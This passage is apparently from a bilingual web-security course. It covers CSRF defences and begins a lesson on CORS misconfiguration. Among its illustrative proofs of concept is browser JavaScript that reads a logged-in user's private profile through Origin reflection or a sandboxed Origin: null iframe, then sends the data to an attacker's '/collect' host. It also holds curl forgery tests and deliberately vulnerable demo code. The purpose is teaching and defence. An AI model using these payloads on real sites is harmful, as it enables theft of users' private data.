<p><strong>Tự kiểm chốt chống CSRF trên server Express hoặc Spring cục bộ trong 10 giây bằng <code>curl</code>:</strong> trước khi mở PR, bắn thử 2 lệnh sau vào server đang chạy trên máy bạn (lệnh minh hoạ — thay đúng URL và cookie phiên của bạn) rồi xác nhận <strong>cả hai</strong> đều trả <code>HTTP/1.1 403 Forbidden</code>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Giả lập request cross-site từ trang độc — phải bị chặn với HTTP 403</span>
curl -i -X POST http://localhost:3000/api/account/email &#92;
  -H 'Origin: https://evil.example' &#92;
  -H 'Sec-Fetch-Site: cross-site' &#92;
  -H 'Content-Type: application/json' &#92;
  -H 'Cookie: sid=&lt;cookie_phien_cua_ban&gt;' &#92;
  -d '{"newEmail":"hacker@evil.example"}'

<span class="tok-comment"># 2. Header same-origin hợp lệ nhưng thiếu X-CSRF-Token — CŨNG phải trả HTTP 403</span>
curl -i -X POST http://localhost:3000/api/account/email &#92;
  -H 'Origin: http://localhost:3000' &#92;
  -H 'Sec-Fetch-Site: same-origin' &#92;
  -H 'Content-Type: application/json' &#92;
  -H 'Cookie: sid=&lt;cookie_phien_cua_ban&gt;' &#92;
  -d '{"newEmail":"hacker@evil.example"}'</code></pre>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Trình duyệt hiện đại mặc định <code>SameSite=Lax</code> rồi — mình có còn cần CSRF token không?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Có — vì hai lý do. Thứ nhất, <strong>chỉ Chrome/Edge (Chromium) mặc định <code>SameSite=Lax</code></strong> khi bỏ trống; Firefox và Safari <em>không</em> mặc định <code>Lax</code>, nên luôn phải khai báo tường minh <code>SameSite=Lax</code>. Thứ hai, kể cả khi đã đặt rõ <code>SameSite=Lax</code>, vẫn cần phòng thủ đa lớp phía server vì <code>SameSite=Lax</code> vẫn gửi cookie cho điều hướng <code>GET</code> cấp cao nhất, hoàn toàn bất lực trước subdomain anh em bị chiếm quyền (<code>promo.labflow.vn</code> là <em>same-site</em> với <code>app.labflow.vn</code>, vượt qua cả <code>SameSite=Strict</code>), vẫn hở cửa sổ 2 phút <code>Lax+POST</code> trên Chrome nếu quên khai báo tường minh, và không áp dụng với luồng <code>SameSite=None</code>. Ghép <code>SameSite=Lax</code> tường minh với <code>Sec-Fetch-Site</code>/<code>Origin</code> và token CSRF gắn theo phiên sẽ bịt kín toàn bộ.</li>
  <li><strong>"XSS và CSRF khác nhau chỗ nào? Cờ <code>HttpOnly</code> có chặn được CSRF không?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> XSS là mã JS kẻ xấu chạy <em>ngay trong origin</em> trang mình nên đọc được response, DOM và <code>localStorage</code>; còn CSRF kích hoạt request giả từ <em>trang khác</em> bằng cách lợi dụng trình duyệt tự gắn cookie và thường không đọc được response. <code>HttpOnly</code> <strong>không</strong> chặn được CSRF vì kẻ xấu chẳng cần JS đọc cookie — chính trình duyệt tự đính cookie <code>HttpOnly</code> vào request giả đó.</li>
  <li><strong>"SPA của em gửi <code>Authorization: Bearer &lt;jwt&gt;</code> thì có miễn nhiễm hoàn toàn với CSRF không?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Các route xác thực <em>duy nhất</em> bằng header tường minh <code>Authorization: Bearer</code> (giữ access token trong RAM, không đọc dự phòng từ cookie) thì miễn nhiễm tự nhiên vì trình duyệt không bao giờ tự gắn header tuỳ biến lên form liên trang. <em>Tuy nhiên</em>, nếu app lưu refresh token trong cookie <code>HttpOnly</code> (mô hình chuẩn ở Bài 4.3), thì <code>/auth/refresh</code> và <code>/auth/logout</code> <strong>vẫn đọc cookie</strong> nên bắt buộc phải bảo vệ bằng <code>SameSite=Lax</code>, <code>Path=/auth</code> và kiểm tra <code>Sec-Fetch-Site</code>/<code>Origin</code>!</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <p><strong>Nhiệm vụ — Chặn Login CSRF trên LabFlow và chứng minh bằng test mới:</strong> Mở tệp <code>chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</code> và nhìn nhánh <code>POST /auth/login</code> — để ý xem nó đang chạy <em>trước</em> chốt <code>checkOriginAndFetchMetadata</code>! Nghĩa là một trang độc có thể giả mạo request đăng nhập liên trang ép nạn nhân chui vào tài khoản của kẻ xấu (Login CSRF).</p>
  <ol>
    <li>Chạy <code>node chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</code> và <code>node chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</code> trên máy bạn rồi đọc kỹ từng dòng kết quả.</li>
    <li>Mở <code>chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</code> và tìm dòng <code>// TODO</code> bên trong <code>createHardenedLabFlowApp</code> → <code>handleRequest</code> ở nhánh <code>POST /auth/login</code>. Gia cố nhánh này để từ chối request đăng nhập liên trang từ trình duyệt nhưng vẫn cho client không phải trình duyệt (app mobile, <code>curl</code> và hàm <code>loginAs()</code> có sẵn trong Demo 4) đi qua. <em>Gợi ý:</em> app mobile và <code>curl</code> không gửi header <code>Sec-Fetch-Site</code> hay <code>Origin</code>, nên chỉ chặn khi các header này <strong>có mặt</strong> và không hợp lệ (<code>cross-site</code>/<code>same-site</code>, hoặc <code>Origin</code> khác <code>allowedOrigin</code> — cách này cũng tự động chặn luôn <code>Origin: null</code> từ iframe sandbox!). Lời giải mẫu 4 dòng đặt ngay đầu nhánh <code>/auth/login</code>:
<pre><code class="language-javascript">const fetchSite = (normHeaders['sec-fetch-site'] || '').toLowerCase();
const origin = normHeaders.origin;
if ((fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none') || (origin &amp;&amp; origin !== allowedOrigin)) {
  return { status: 403, headers: {}, body: { error: 'LOGIN_CSRF_BLOCKED' } };
}</code></pre>
    </li>
    <li>Mở <code>chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code> và thêm Test số 8 gửi một <code>POST /auth/login</code> liên trang với <code>origin: 'https://evil-promo.example'</code> cùng <code>'sec-fetch-site': 'cross-site'</code>, kiểm khẳng định <code>res.status === 403</code> và <code>res.body.error === 'LOGIN_CSRF_BLOCKED'</code> trong khi các lần đăng nhập cùng origin cũ vẫn xanh.</li>
    <li>Chạy <code>node --test chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code> để xác nhận toàn bộ 7 test cũ và test Login CSRF mới đều xanh.</li>
  </ol>
  <p><strong>Đạt khi:</strong> lệnh <code>node --test chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code> in ra <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, và bạn tự giải thích được trong 1 câu vì sao ngay cả <code>POST /auth/login</code> cũng cần chống CSRF.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">CSRF — Cross-Site Request Forgery (giả mạo request liên trang)</span><span class="v">Kiểu tấn công lừa trình duyệt của người đang đăng nhập tự gửi request đổi dữ liệu kèm cookie được đính sẵn.</span></div>
  <div class="kv"><span class="k">SameSite=Lax (cờ cookie cùng site mức linh hoạt)</span><span class="v">Chặn gửi cookie trên form POST và request ngầm liên trang, nhưng vẫn cho gửi khi bấm link GET cấp cao nhất.</span></div>
  <div class="kv"><span class="k">Same-Site vs. Same-Origin (cùng site vs. cùng nguồn gốc)</span><span class="v">Same-Site chỉ so <code>scheme + eTLD+1</code> (subdomain anh em vẫn khớp); Same-Origin đòi khớp tuyệt đối <code>scheme + host + port</code>.</span></div>
  <div class="kv"><span class="k">Synchronizer Token Pattern (mẫu token đồng bộ)</span><span class="v">Cách chống CSRF có trạng thái: lưu token bí mật riêng từng phiên trên server và đối chiếu trên mọi thao tác ghi.</span></div>
  <div class="kv"><span class="k">Signed Double-Submit Cookie (cookie gửi kép có ký HMAC)</span><span class="v">Cách chống CSRF phi trạng thái ghép cookie <code>__Host-</code> với header cùng giá trị và được server ký HMAC-SHA256 gắn với phiên.</span></div>
  <div class="kv"><span class="k">Fetch Metadata — <code>Sec-Fetch-Site</code> (siêu dữ liệu truy xuất)</span><span class="v">Header do trình duyệt tự gắn (JS không giả được) báo request là <code>same-origin</code>, <code>same-site</code>, <code>cross-site</code> hay <code>none</code>.</span></div>
  <div class="kv"><span class="k">Cookie Tossing (cấy cookie từ subdomain)</span><span class="v">Kẻ xấu đứng trên subdomain anh em bị XSS đặt cookie phạm vi <code>Domain</code> rộng để qua mặt Double-Submit Cookie không ký.</span></div>
  <div class="kv"><span class="k">Login CSRF (giả mạo đăng nhập)</span><span class="v">Ép trình duyệt nạn nhân đăng nhập vào tài khoản của kẻ xấu để nạn nhân vô tình lưu dữ liệu nhạy cảm vào đó.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>CSRF lợi dụng việc trình duyệt tự động gắn cookie (kể cả cookie <code>HttpOnly</code>) — kẻ xấu không hề đọc trộm cookie mà chỉ mượn phiên đang sống của nạn nhân từ một trang web khác.</li>
  <li>Chỉ dùng <code>POST</code> và JSON chưa chặn được CSRF: form HTML thường gửi liên trang không cần CORS preflight, còn form <code>enctype="text/plain"</code> nhét lọt JSON hợp lệ nếu server quên kiểm chặt <code>Content-Type: application/json</code>.</li>
  <li><code>SameSite=Lax</code> khai báo tường minh đã đổi cuộc chơi bằng cách chặn hầu hết form <code>POST</code> liên trang (nhớ: Firefox và Safari không mặc định <code>Lax</code> khi bỏ trống!), nhưng vẫn có điểm mù: <code>GET</code> đổi dữ liệu, subdomain cùng site (vượt qua cả <code>SameSite=Strict</code>!), cửa sổ 2 phút <code>Lax+POST</code> trên Chrome nếu bỏ trống, và luồng <code>SameSite=None</code>.</li>
  <li>Phòng thủ đa lớp chuẩn production: cookie <code>__Host-</code> + <code>SameSite=Lax</code> tường minh + cấm <code>GET</code> đổi dữ liệu + kiểm <code>Sec-Fetch-Site</code>/khớp chính xác <code>Origin</code> + Synchronizer Token hoặc Signed Double-Submit Cookie so sánh bằng <code>crypto.timingSafeEqual</code>.</li>
  <li>Bên Node.js tuyệt đối không cài gói <code>csurf</code> đã ngừng bảo trì; bên Spring Boot 3 / Spring Security 6 luôn giữ <code>CsrfFilter</code> bật cho mọi app có dùng cookie (ghép <code>SpaCsrfTokenRequestHandler</code> cùng <code>CsrfCookieFilter</code> để buộc gửi cookie <code>XSRF-TOKEN</code> đang tải trễ cho SPA) và chỉ tắt khi API thuần <code>Authorization: Bearer</code> phi trạng thái.</li>
  <li>Khoá mọi chốt chống CSRF bằng bộ test hồi quy <code>node:test</code> chạy tự động trong CI để không lần refactor nào âm thầm mở lại lỗ hổng.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Request Forgery Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn mực nhất về Synchronizer Token, Signed Double-Submit Cookie, Fetch Metadata và giới hạn của SameSite.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/csrf" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — CSRF</span><span class="lc-sub">Kho bài lab tương tác miễn phí luyện thực chiến vượt SameSite, ghi đè phương thức, lỗi kiểm Referer và lỗi token CSRF.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/352.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-352: Cross-Site Request Forgery (CSRF)</span><span class="lc-sub">Đặc tả chính thức về điểm yếu CWE-352, điều kiện khai thác và hệ thống biện pháp giảm thiểu hay trích trong báo cáo bảo mật.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Sec-Fetch-Site" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Sec-Fetch-Site (Fetch Metadata)</span><span class="lc-sub">Quy tắc chuẩn trình duyệt cho các giá trị same-origin, same-site, cross-site và none dùng trong lớp chống CSRF hiện đại.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie" target="_blank" rel="noopener">
  <span class="lc-ico">🍪</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Set-Cookie</span><span class="lc-sub">Tài liệu chuẩn về SameSite=Lax/Strict/None, tiền tố __Host- và cách trình duyệt thực thi từng thuộc tính cookie.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/exploits/csrf.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — Cross Site Request Forgery (CSRF)</span><span class="lc-sub">Hướng dẫn chính thức Spring Security 6 về CsrfFilter, che dấu XOR chống BREACH và SpaCsrfTokenRequestHandler cho SPA.</span></span>
</a>
<a class="link-card" href="/courses/authentication" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Đọc thêm: Khoá Authentication</span><span class="lc-sub">Đi sâu vào kiến trúc đăng nhập trọn vẹn, cookie phiên, tham số state trong OAuth (cũng để chống CSRF!) và luồng refresh token.</span></span>
</a>
<a class="link-card" href="/courses/spring-boot" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Đọc thêm: Khoá Spring Boot</span><span class="lc-sub">Xây hoàn chỉnh backend Spring Boot 3 với chuỗi lọc Spring Security, controller và test bảo mật tự động bằng MockMvc.</span></span>
</a>
</div>
`,
    },
    {
      title: "5.2 — CORS misconfigurations|||5.2 — Cấu hình CORS sai",
      slug: "sec-5-2-cors",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc Same-Origin Policy và cơ chế CORS (Simple Request vs Preflight OPTIONS), lý do Origin * kèm credentials bị trình duyệt chặn rồi đẩy dev vào bẫy phản chiếu Origin, 4 lỗi regex/Origin: null hay gặp, sự khác nhau giữa CORS và CSRF, cấu hình chuẩn production trên Node.js/Express/Next.js/Nginx và Spring Boot 3, kèm 4 demo chạy thật và 7 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 5 · Lesson 5.2 · CSRF, CORS and clickjacking</span>
<h2>When a shortcut turns off your browser's glass shield — SOP, CORS, and misconfigurations</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>, you saw how CSRF lets an attacker trigger a blind <em>write</em> action on your behalf without reading the server's reply. Now flip the coin: what if a single careless response header tells your browser to hand an attacker's JavaScript the full <em>read</em> access to your private API responses — your email, reserved lab schedule, API keys, and even your CSRF tokens? That vulnerability is a <strong>CORS misconfiguration</strong> — tracked under <strong>CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)</strong> and <strong>CWE-346 (Origin Validation Error)</strong>, and mapped in <strong>OWASP Top 10:2025</strong> to <strong>A02:2025 Security Misconfiguration</strong> (formerly <strong>A05:2021 Security Misconfiguration</strong>) alongside <strong>A01:2025 Broken Access Control</strong> (formerly <strong>A01:2021 Broken Access Control</strong>). In this lesson you will learn Same-Origin Policy and CORS from scratch, see why browsers reject wildcard <code>*</code> with credentials yet developers accidentally replace it with arbitrary <code>Origin</code> reflection, bust four flawed regex and <code>Origin: null</code> checks live, separate CORS from CSRF once and for all, configure production CORS on Node.js/Express/Next.js/Nginx and Spring Boot 3, and lock every guarantee with seven automated regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every CORS exploit, regex bypass, and preflight simulation in this lesson runs strictly inside your own local Node.js process on synthetic LabFlow data in memory. Never probe, scrape, or exploit CORS headers on university portals, classmates' servers, or any external site you do not own with explicit written authorization.</div>

<h3>Same-Origin Policy and CORS from scratch — why browsers block cross-origin reads</h3>
<p>Start with an everyday picture. Imagine a university records office (<code>api.labflow.vn</code>) separated from the hallway by a thick glass partition — that glass partition is your browser's <strong>Same-Origin Policy (SOP)</strong>. Staff sitting inside the official portal desk (<code>app.labflow.vn</code>) are allowed to read folders handed through the window. A stranger standing in the hallway (<code>evil-promo.example</code>) might still slip a simple paper form through the mail slot (that is why simple-request CSRF in Lesson 5.1 works!), yet the glass partition strictly stops that stranger from reaching in to read any private reply coming back out.</p>
<p>Now suppose the university genuinely builds a separate frontend desk at <code>https://app.labflow.vn</code> that needs to read JSON from <code>https://api.labflow.vn</code>. Because those two addresses have different hosts, the browser's glass partition blocks JavaScript on <code>app.labflow.vn</code> from reading responses from <code>api.labflow.vn</code> by default. To open a controlled pass-through window, the API server attaches a signed permission slip to its HTTP response — <strong>Cross-Origin Resource Sharing (CORS)</strong> headers such as <code>Access-Control-Allow-Origin</code>. Your browser reads that slip: if the slip explicitly names the calling page's origin, the browser opens the glass window and delivers the JSON body to JavaScript; if not, the browser drops the response from JavaScript and prints a red CORS error in DevTools Console.</p>
<p>Every software student runs into this at 2 AM before a project demo: your Next.js frontend runs on <code>http://localhost:3000</code>, your Express or Spring Boot API runs on <code>http://localhost:4000</code>, you call <code>fetch()</code>, and Chrome throws a wall of red text — <em>"Access to fetch ... has been blocked by CORS policy"</em>. What if browsers had no SOP at all? Then the moment you opened any shady meme page or ad tab while logged into your bank, email, or student portal, that random tab's JavaScript could silently call <code>fetch('https://bank.example/api/transactions', { credentials: 'include' })</code> and read every byte of your private history.</p>

<div class="callout ok"><strong>Core mental model to memorize:</strong> CORS is <strong>NOT</strong> a firewall that protects your backend — <strong>CORS is a controlled relaxation of the browser's Same-Origin Policy</strong>. Non-browser clients like <code>curl</code>, Postman, Python scripts, or server-to-server bots never enforce SOP or CORS at all. When you misconfigure CORS, you are not "forgetting to turn on security" — you are actively handing attackers a pass to switch off the browser's built-in glass shield.</div>

<p>To understand which requests are cross-origin, you must know the exact definition of an <strong>Origin</strong>. Under the HTML and URL standards, an origin is the strict three-part tuple <code>(scheme, host, port)</code>. Change even one of those three parts and the browser treats the two pages as <strong>cross-origin</strong>:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1. Scheme (protocol)</span><span class="lz-v"><code>http://</code> and <code>https://</code> are different origins even on the exact same domain. A plaintext HTTP page is NEVER same-origin with an HTTPS API.</span></div>
<div class="lz-layer"><span class="lz-k">2. Host (domain / subdomain)</span><span class="lz-v"><code>app.labflow.vn</code> and <code>api.labflow.vn</code> are different hosts, so they are <strong>cross-origin</strong> — even though <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a> showed they are <strong>same-site</strong> for cookies!</span></div>
<div class="lz-layer"><span class="lz-k">3. Port</span><span class="lz-v"><code>http://localhost:3000</code> and <code>http://localhost:4000</code> differ in port, which is why local Next.js + Express development triggers CORS immediately. (Default ports 80 for HTTP and 443 for HTTPS are implicit.)</span></div>
<div class="lz-layer"><span class="lz-k">Path does NOT matter</span><span class="lz-v"><code>https://app.labflow.vn/login</code> and <code>https://app.labflow.vn/api/profile</code> share the exact same tuple, so they are <strong>same-origin</strong> and require zero CORS headers.</span></div>
</div>

<table>
<thead>
<tr>
<th>Candidate URL (compared with <code>https://app.labflow.vn</code>)</th>
<th>Same-Origin?</th>
<th>Same-Site?</th>
<th>Why</th>
</tr>
</thead>
<tbody>
<tr>
<td><code>https://app.labflow.vn/api/profile</code></td>
<td>Yes</td>
<td>Yes</td>
<td>Identical scheme (<code>https</code>), host (<code>app.labflow.vn</code>), and implicit port (<code>443</code>).</td>
</tr>
<tr>
<td><code>https://api.labflow.vn/profile</code></td>
<td><strong>No</strong></td>
<td>Yes</td>
<td>Different subdomain host (<code>api</code> vs <code>app</code>) triggers CORS, though cookies treat both as same-site.</td>
</tr>
<tr>
<td><code>http://app.labflow.vn/</code></td>
<td><strong>No</strong></td>
<td>No (schemeful)</td>
<td>Scheme downgraded from <code>https</code> to <code>http</code>; never trust HTTP origins from an HTTPS API.</td>
</tr>
<tr>
<td><code>https://app.labflow.vn:8443/</code></td>
<td><strong>No</strong></td>
<td>Yes</td>
<td>Different port (<code>8443</code> vs default <code>443</code>) means a distinct origin.</td>
</tr>
<tr>
<td><code>http://localhost:3000</code> vs <code>:4000</code></td>
<td><strong>No</strong></td>
<td>Yes</td>
<td>Different local ports require explicit local dev allowlisting or a dev proxy.</td>
</tr>
<tr>
<td><code>https://evil-promo.example/</code></td>
<td><strong>No</strong></td>
<td>No</td>
<td>Completely different registrable domain — both cross-origin and cross-site.</td>
</tr>
</tbody>
</table>

<p>Whenever JavaScript makes a cross-origin <code>fetch()</code> or <code>XMLHttpRequest</code> call, the browser runs a strict four-step protocol:</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Browser tags Origin</span><span class="lz-d">The browser automatically attaches an unforgeable <code>Origin: https://caller.example</code> header to the request (JavaScript cannot spoof or overwrite the <code>Origin</code> header).</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Simple or Preflight?</span><span class="lz-d">Simple requests (<code>GET</code>/<code>HEAD</code>/<code>POST</code> with basic headers and form/text body) go straight through. Non-simple requests (<code>PUT</code>/<code>DELETE</code>, <code>application/json</code>, <code>Authorization</code>, <code>X-CSRF-Token</code>) trigger an automatic <code>OPTIONS</code> preflight first — without cookies.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Server stamps CORS headers</span><span class="lz-d">The backend checks <code>Origin</code> against a strict allowlist and, only if matched, returns <code>Access-Control-Allow-Origin</code> (plus <code>Access-Control-Allow-Credentials: true</code> when cookies/auth are allowed) and <code>Vary: Origin</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Browser enforces SOP</span><span class="lz-d">If the response headers match the Fetch Standard rules for this page's origin and credentials mode, JavaScript receives the response body; otherwise the browser hides the body and throws a network <code>TypeError</code>.</span></div>
</div>

<h3>Origin * with credentials, arbitrary Origin reflection, and Origin: null — live exploit on LabFlow</h3>
<p>Now look at the two headlines in this lesson's syllabus — <strong>Origin <code>*</code> with credentials</strong> and <strong>Origin reflection</strong> — because in real life the first one directly causes the second.</p>
<p>Suppose a developer hits a CORS error on an authenticated endpoint (<code>GET /api/student/profile</code>) called with <code>fetch(..., { credentials: 'include' })</code>. Their first instinct is to put <code>Access-Control-Allow-Origin: *</code> alongside <code>Access-Control-Allow-Credentials: true</code>. Fortunately, the browser specification explicitly <strong>forbids</strong> this combination: Chrome refuses to expose the response and prints a clear error saying wildcard <code>*</code> cannot be used when the request's credentials mode is <code>'include'</code>.</p>
<p>Why is that actually a trap? Because the developer copies that error message into a search engine at midnight, finds a two-line "quick fix", and changes the server to echo whatever <code>req.headers.origin</code> arrived straight back into <code>Access-Control-Allow-Origin</code> alongside <code>Access-Control-Allow-Credentials: true</code> — or writes <code>cors({ origin: true, credentials: true })</code> in Express! Instantly, the red console error vanishes, the project demo works, and the developer unknowingly ships a <strong>total breakdown of Same-Origin Policy</strong>.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-2-cors-a1.webp" alt="How arbitrary Origin reflection breaks Same-Origin Policy: the vulnerable server mirrors the malicious page's Origin onto Access-Control-Allow-Origin together with Access-Control-Allow-Credentials, causing the user's browser to unlock the private response for the attacker's JavaScript."></p>
<p>Look at the illustration above to trace the failure end to end. On the left, the attacker's page sends a credentialed cross-origin request across the browser's translucent glass shield toward the application vault on the right. Instead of consulting a fixed allowlist, the vulnerable backend runs a careless mirror stamp that copies the stranger's emblem directly onto an official permission pass together with the golden credential seal. Seeing an exact match plus credentials permission, the browser's glass shield slides wide open and hands the victim's private folder straight to the attacker's JavaScript.</p>

<p>Wait — what if you use <code>Access-Control-Allow-Origin: *</code> <strong>without</strong> <code>Access-Control-Allow-Credentials: true</code>? For a genuinely public, unauthenticated read-only API (such as a public course catalog, open weather feed, or public font/CDN asset), <code>*</code> without credentials is completely fine and intentional. However, what if an internal company admin panel sits on a private intranet (for example <code>http://internal-hr.corp</code> reachable only over campus/office VPN) with no login cookie because it trusts internal network IPs? If that intranet service sets <code>Access-Control-Allow-Origin: *</code>, any malicious website an employee visits on the public internet can use the employee's browser as a bridge to <code>fetch('http://internal-hr.corp/api/salaries')</code> without needing credentials and read the entire internal response!</p>

<p>Here is what the attacker's browser payload actually looks like on <code>evil-promo.example</code> — just six lines of ordinary JavaScript (illustrative browser PoC; not executed directly in Node, same behavior as Demo 1 below):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- Attacker page hosted at https://evil-promo.example (illustrative PoC) --&gt;</span>
<span class="tok-comment">&lt;!-- Succeeds when session cookie is SameSite=None; Secure, or browser omits Lax default --&gt;</span>
&lt;script&gt;
  <span class="tok-comment">// 1. Arbitrary Origin reflection exploit (steals private profile + API key + CSRF token)</span>
  fetch(<span class="tok-string">'https://api.labflow.vn/v2-reflect/profile'</span>, { credentials: <span class="tok-string">'include'</span> })
    .then((r) =&gt; r.json())
    .then((secretData) =&gt; {
      <span class="tok-comment">// Exfiltrate stolen JSON to attacker's collector endpoint</span>
      fetch(<span class="tok-string">'https://evil-promo.example/collect'</span>, {
        method: <span class="tok-string">'POST'</span>,
        body: JSON.stringify(secretData),
      });
    });
&lt;/script&gt;

<span class="tok-comment">&lt;!-- 2. Origin: null exploit using a sandboxed iframe --&gt;</span>
&lt;iframe sandbox=<span class="tok-string">"allow-scripts allow-top-navigation allow-forms"</span>
        srcdoc=<span class="tok-string">"&lt;script&gt;fetch('https://api.labflow.vn/v3-null/profile',{credentials:'include'}).then(r=&gt;r.text()).then(d=&gt;fetch('https://evil-promo.example/collect',{method:'POST',body:d}));&lt;/script&gt;"</span>&gt;
&lt;/iframe&gt;</code></pre>

<div class="callout warn"><strong>Crucial modern-browser precondition (connecting back to <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>):</strong> calling <code>fetch(..., { credentials: 'include' })</code> from <code>evil-promo.example</code> does <strong>NOT</strong> automatically send a cookie that has <code>SameSite=Lax</code> (which is Chromium's modern default when <code>SameSite</code> is omitted, and the recommended explicit setting in Lesson 5.1) — because a cross-site <code>fetch()</code> subrequest drops <code>SameSite=Lax</code> cookies and receives <code>401</code>! A credentialed CORS exploit only receives the victim's session cookie when at least one of these real-world conditions holds: (1) the session cookie is marked <code>SameSite=None; Secure</code> (common in cross-site SSO, embedded apps, or legacy configs), (2) the attacker runs JavaScript from a <strong>same-site</strong> origin — such as a sibling subdomain with XSS (<code>https://blog.labflow.vn</code> → <code>https://api.labflow.vn</code> is cross-origin yet <em>same-site</em>, so even <code>SameSite=Lax</code> attaches the cookie!) or an unencrypted HTTP subdomain intercepted via MITM on browsers/setups without schemeful same-site enforcement, or (3) the victim uses an older browser (or a browser like Firefox/Safari when the server omitted <code>SameSite</code> entirely). <strong>Bottom line:</strong> <code>SameSite=Lax</code> narrows the attack surface dramatically, yet it NEVER replaces an exact CORS allowlist!</div>

<p>Notice the second snippet: <code>&lt;iframe sandbox="allow-scripts ..."&gt;</code>. When a browser renders a sandboxed iframe without <code>allow-same-origin</code>, the specification assigns it an opaque origin serialized as the literal string <code>Origin: null</code> (which is also treated as cross-site, so it requires <code>SameSite=None; Secure</code> or a legacy/non-Lax cookie to attach cookies). Developers often add <code>'null'</code> to their CORS allowlist during student projects so they can double-click a local <code>index.html</code> (<code>file://</code>) and call their API — then forget to remove it before deployment. Any attacker on the internet can trigger <code>Origin: null</code> on demand with a one-line sandboxed iframe!</p>

<p>Now run Demo 1 on your own machine to watch all five cases side by side — wildcard <code>*</code> with credentials, arbitrary <code>Origin</code> reflection and trusted <code>Origin: null</code> under <code>SameSite=None; Secure</code>, and then what happens once <code>SameSite=Lax</code> is turned on (blocking <code>evil-promo.example</code> at <code>401</code>, yet STILL leaking everything to a same-site sibling subdomain <code>blog.labflow.vn</code> hit by XSS):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-5-2-cors/01-cors-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Key excerpt from chay/sec-5-2-cors/01-cors-loi-va-khai-thac.mjs</span>
function simulateBrowserFetch({ pageOrigin, path, credentialsMode, cookieSameSite = <span class="tok-string">'None'</span> }) {
  const reqHeaders = { origin: pageOrigin };
  const sameSite = isSameSiteWithApi(pageOrigin);
  let cookieSent = false;

  if (credentialsMode === <span class="tok-string">'include'</span>) {
    <span class="tok-comment">// In fetch() subrequests, SameSite=Lax/Strict drops the cookie cross-site;</span>
    <span class="tok-comment">// cookie is sent only if SameSite=None; Secure OR caller is same-site!</span>
    if (cookieSameSite === <span class="tok-string">'None'</span> || sameSite) {
      reqHeaders.cookie = &#96;sid=&#36;{VALID_SESSION}&#96;;
      cookieSent = true;
    }
  }
  const res = handleVulnerableApi({ path, headers: reqHeaders });
  <span class="tok-comment">// ... browser then enforces Fetch Standard ACAO / ACAC checks ...</span>
}

function handleVulnerableApi({ path, headers }) {
  const origin = headers.origin;
  <span class="tok-comment">// ... session cookie verification (returns 401 if cookie missing) ...</span>

  <span class="tok-comment">// BUG 1: Wildcard * combined with credentials: true (browser blocks JS read)</span>
  if (path === <span class="tok-string">'/v1-wildcard/profile'</span>) {
    return {
      status: 200,
      headers: {
        <span class="tok-string">'content-type'</span>: <span class="tok-string">'application/json'</span>,
        <span class="tok-string">'access-control-allow-origin'</span>: <span class="tok-string">'*'</span>,
        <span class="tok-string">'access-control-allow-credentials'</span>: <span class="tok-string">'true'</span>,
      },
      body: STUDENT_PROFILE,
    };
  }

